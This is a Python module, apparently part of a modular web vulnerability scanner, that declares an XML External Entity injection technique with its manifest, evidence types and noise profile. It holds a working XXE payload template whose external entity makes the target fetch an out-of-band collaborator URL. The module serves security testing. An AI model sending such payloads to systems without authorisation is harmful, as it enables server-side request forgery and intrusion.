"""What ``xxe`` declares about itself.

XML External Entity injection: a parameter's value is parsed as XML and an
external entity reference causes the server to fetch a URL we control. The
proof is that our collaborator recorded the server arriving — the same shape as
blind SSRF, and the same verifier.

This technique reuses the existing ``oob.read`` verifier — no new verifier, no
kernel change. The acid test: nothing outside ``techniques/xxe/`` needs to
change, and deleting this folder leaves the engine unchanged.
"""

from __future__ import annotations

from ...kernel.evidence import EVIDENCE_OOB, EVIDENCE_REFLECTION, EVIDENCE_SEMANTIC
from ...kernel.manifest import NoiseProfile, TechniqueManifest
from ...kernel.technique import CAP_INFLUENCE_REMOTE_FETCH, KIND_HTTP

NAME = "xxe"

#: The postcondition: an outbound request from the target was observed. Open
#: vocabulary (not a kernel constant), so it lives here.
POSTCONDITION_SERVER_SIDE_FETCH = "server_side_request_observed"

#: The XXE payload template. The {sentinel} placeholder is replaced by the
#: per-probe OOB sentinel so an interaction can be attributed to this attempt.
XXE_PAYLOAD = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    "<!DOCTYPE root [<!ENTITY xxe SYSTEM \"{sentinel}\">]>"
    "<root>&xxe;</root>"
)

MANIFEST = TechniqueManifest(
    name=NAME,
    vuln_class="xxe",
    title="XML External Entity injection",
    description=(
        "A parameter's value is parsed as XML and an external entity reference "
        "causes the server to fetch a URL we supply. Proposed from the response "
        "echoing the collaborator's answer; confirmed by an interaction record "
        "on the collaborator itself."
    ),
    preconditions=(CAP_INFLUENCE_REMOTE_FETCH,),
    gate_where=("query", "body", "path"),
    postconditions=(POSTCONDITION_SERVER_SIDE_FETCH,),
    produces=(EVIDENCE_REFLECTION, EVIDENCE_SEMANTIC),
    verification_needs=EVIDENCE_OOB,
    noise=NoiseProfile(
        requests_per_surface=1,
        burstiness=0.0,
        fingerprint_distance=0.0,
        requires_browser=False,
    ),
    transports=(KIND_HTTP,),
)

__all__ = ["MANIFEST", "NAME", "POSTCONDITION_SERVER_SIDE_FETCH", "XXE_PAYLOAD"]
